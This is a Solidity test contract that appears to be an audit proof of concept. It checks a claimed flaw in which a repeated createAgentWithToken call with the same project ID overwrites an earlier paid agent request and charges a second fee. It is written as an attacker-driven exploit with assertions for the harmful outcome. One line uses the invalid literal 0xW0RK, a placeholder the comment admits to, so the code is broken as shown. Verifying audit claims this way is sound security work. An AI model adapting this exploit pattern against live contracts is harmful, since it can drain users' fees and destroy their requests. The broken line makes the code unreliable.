// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_205_L03_r2 is ExhibitHarness {
    bytes32 private constant PID = bytes32(uint256(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980));
    string private constant PROPOSAL = "base64Proposal";
    string private constant URL1 = "https://server-one.example";
    string private constant URL2 = "https://server-two.example";
    uint256 private constant COST = 100e18;

    address private attacker;
    address private worker;

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);

        attacker = vm.addr(0xBAD);
        worker = vm.addr(0xW0RK); // placeholder replaced below
        worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

        mockToken.mint(attacker, 1000e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        _victim(attacker);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);
    }

    function exploit() internal override {
        _setup();

        // First paid agent creation for projectId PID
        vm.prank(attacker);
        bytes32 req1 = blueprint.createAgentWithToken(PID, PROPOSAL, address(0), URL1, address(mockToken));

        assertEq(mockToken.balanceOf(attacker), 1000e18 - COST, "first fee paid");

        // Attack: same block, same projectId + proposal, different serverURL.
        // If the claimed overwrite exists, this succeeds and clobbers req1.
        bool overwrote = false;
        vm.prank(attacker);
        try blueprint.createAgentWithToken(PID, PROPOSAL, address(0), URL2, address(mockToken)) returns (bytes32) {
            overwrote = true;
        } catch {}

        // Claim says the second (paid) request overwrites the first and one is lost.
        // Assert the harmful outcome: a second fee charged and the first request destroyed.
        assertTrue(overwrote, "overwrite did not happen: second createAgent reverted (projectId already exists)");
        assertEq(mockToken.balanceOf(attacker), 1000e18 - 2 * COST, "two fees should have been charged");
    }
}
